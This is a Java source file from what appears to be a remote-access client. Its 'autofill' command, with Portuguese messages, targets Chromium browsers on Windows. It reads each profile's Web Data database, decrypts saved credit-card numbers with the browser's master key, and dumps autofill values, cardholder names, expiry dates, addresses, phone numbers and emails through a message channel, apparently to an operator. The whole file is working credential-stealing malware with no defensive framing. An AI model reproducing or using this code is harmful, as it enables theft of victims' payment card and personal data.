package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.sql.Connection;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.List;

public class ClientCommandAutoFill extends ClientCommand {

    public ClientCommandAutoFill() {
        super("autofill");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (!System.getProperty("os.name").toLowerCase().contains("win")) {
            msg("> Disponível apenas no Windows.");
            return;
        }

        msg("> Extraindo dados de preenchimento automático dos navegadores...\n");

        List<ClientBrowserUtils.BrowserProfile> browsers = ClientBrowserUtils.findChromiumBrowsers();
        if (browsers.isEmpty()) {
            msg("Nenhum navegador Chromium encontrado.");
            return;
        }

        int totalEntries = 0;

        for (ClientBrowserUtils.BrowserProfile browser : browsers) {
            byte[] masterKey = ClientBrowserUtils.getMasterKey(browser.userDataPath);
            List<String> profiles = ClientBrowserUtils.findProfiles(browser.userDataPath);

            for (String profile : profiles) {
                String profilePath = profile.isEmpty() ? browser.userDataPath : browser.userDataPath + "\\" + profile;

                // Autofill data
                totalEntries += extractAutofill(browser, profile, profilePath);

                // Credit cards
                totalEntries += extractCreditCards(browser, profile, profilePath, masterKey);

                // Addresses
                totalEntries += extractAddresses(browser, profile, profilePath);
            }
        }

        msg("> Total: " + totalEntries + " dados de autofill extraídos");
    }

    private int extractAutofill(ClientBrowserUtils.BrowserProfile browser, String profile, String profilePath) {
        String dbPath = profilePath + "\\Web Data";
        Connection conn = ClientBrowserUtils.connectDb(dbPath);
        if (conn == null) return 0;

        Statement stmt = null;
        ResultSet rs = null;
        try {
            stmt = conn.createStatement();
            rs = stmt.executeQuery("SELECT name, value, count FROM autofill ORDER BY count DESC LIMIT 100");

            StringBuilder sb = new StringBuilder();
            sb.append("=== ").append(browser.name).append(" Autofill");
            if (!profile.isEmpty()) sb.append(" [").append(profile).append("]");
            sb.append(" ===\n");

            int count = 0;
            while (rs.next()) {
                String name = rs.getString("name");
                String value = rs.getString("value");
                int useCount = rs.getInt("count");

                sb.append("  ").append(name).append(": ").append(truncate(value, 50));
                sb.append(" (usado ").append(useCount).append("x)\n");
                count++;
            }

            if (count > 0) {
                msg(sb.toString());
            }
            return count;
        } catch (Exception e) {
            return 0;
        } finally {
            ClientBrowserUtils.closeQuietly(rs);
            ClientBrowserUtils.closeQuietly(stmt);
            ClientBrowserUtils.closeQuietly(conn);
        }
    }

    private int extractCreditCards(ClientBrowserUtils.BrowserProfile browser, String profile, String profilePath, byte[] masterKey) {
        String dbPath = profilePath + "\\Web Data";
        Connection conn = ClientBrowserUtils.connectDb(dbPath);
        if (conn == null) return 0;

        Statement stmt = null;
        ResultSet rs = null;
        try {
            stmt = conn.createStatement();
            rs = stmt.executeQuery("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards");

            StringBuilder sb = new StringBuilder();
            sb.append("=== ").append(browser.name).append(" Cartões de Crédito");
            if (!profile.isEmpty()) sb.append(" [").append(profile).append("]");
            sb.append(" ===\n");

            int count = 0;
            while (rs.next()) {
                String name = rs.getString("name_on_card");
                int month = rs.getInt("expiration_month");
                int year = rs.getInt("expiration_year");
                byte[] encNumber = rs.getBytes("card_number_encrypted");

                String cardNumber = ClientBrowserUtils.decryptValue(encNumber, masterKey);

                sb.append("  Nome: ").append(name).append("\n");
                sb.append("  Número: ").append(cardNumber).append("\n");
                sb.append("  Validade: ").append(String.format("%02d/%d", month, year)).append("\n");
                sb.append("  ---\n");
                count++;
            }

            if (count > 0) {
                msg(sb.toString());
            }
            return count;
        } catch (Exception e) {
            return 0;
        } finally {
            ClientBrowserUtils.closeQuietly(rs);
            ClientBrowserUtils.closeQuietly(stmt);
            ClientBrowserUtils.closeQuietly(conn);
        }
    }

    private int extractAddresses(ClientBrowserUtils.BrowserProfile browser, String profile, String profilePath) {
        String dbPath = profilePath + "\\Web Data";
        Connection conn = ClientBrowserUtils.connectDb(dbPath);
        if (conn == null) return 0;

        Statement stmt = null;
        ResultSet rs = null;
        try {
            stmt = conn.createStatement();
            rs = stmt.executeQuery("SELECT " +
                    "company_name, street_address, city, state, zipcode, country_code, " +
                    "phone_number, email " +
                    "FROM autofill_profiles LIMIT 50");

            StringBuilder sb = new StringBuilder();
            sb.append("=== ").append(browser.name).append(" Endereços Salvos");
            if (!profile.isEmpty()) sb.append(" [").append(profile).append("]");
            sb.append(" ===\n");

            int count = 0;
            while (rs.next()) {
                String company = rs.getString("company_name");
                String street = rs.getString("street_address");
                String city = rs.getString("city");
                String state = rs.getString("state");
                String zip = rs.getString("zipcode");
                String country = rs.getString("country_code");
                String phone = rs.getString("phone_number");
                String email = rs.getString("email");

                if (street != null && !street.isEmpty()) sb.append("  Endereço: ").append(street).append("\n");
                if (city != null && !city.isEmpty()) sb.append("  Cidade: ").append(city).append(", ").append(state).append(" ").append(zip).append("\n");
                if (country != null && !country.isEmpty()) sb.append("  País: ").append(country).append("\n");
                if (company != null && !company.isEmpty()) sb.append("  Empresa: ").append(company).append("\n");
                if (phone != null && !phone.isEmpty()) sb.append("  Telefone: ").append(phone).append("\n");
                if (email != null && !email.isEmpty()) sb.append("  Email: ").append(email).append("\n");
                sb.append("  ---\n");
                count++;
            }

            if (count > 0) {
                msg(sb.toString());
            }
            return count;
        } catch (Exception e) {
            return 0;
        } finally {
            ClientBrowserUtils.closeQuietly(rs);
            ClientBrowserUtils.closeQuietly(stmt);
            ClientBrowserUtils.closeQuietly(conn);
        }
    }

    private String truncate(String s, int max) {
        if (s == null) return "";
        return s.length() > max ? s.substring(0, max) + "..." : s;
    }
}
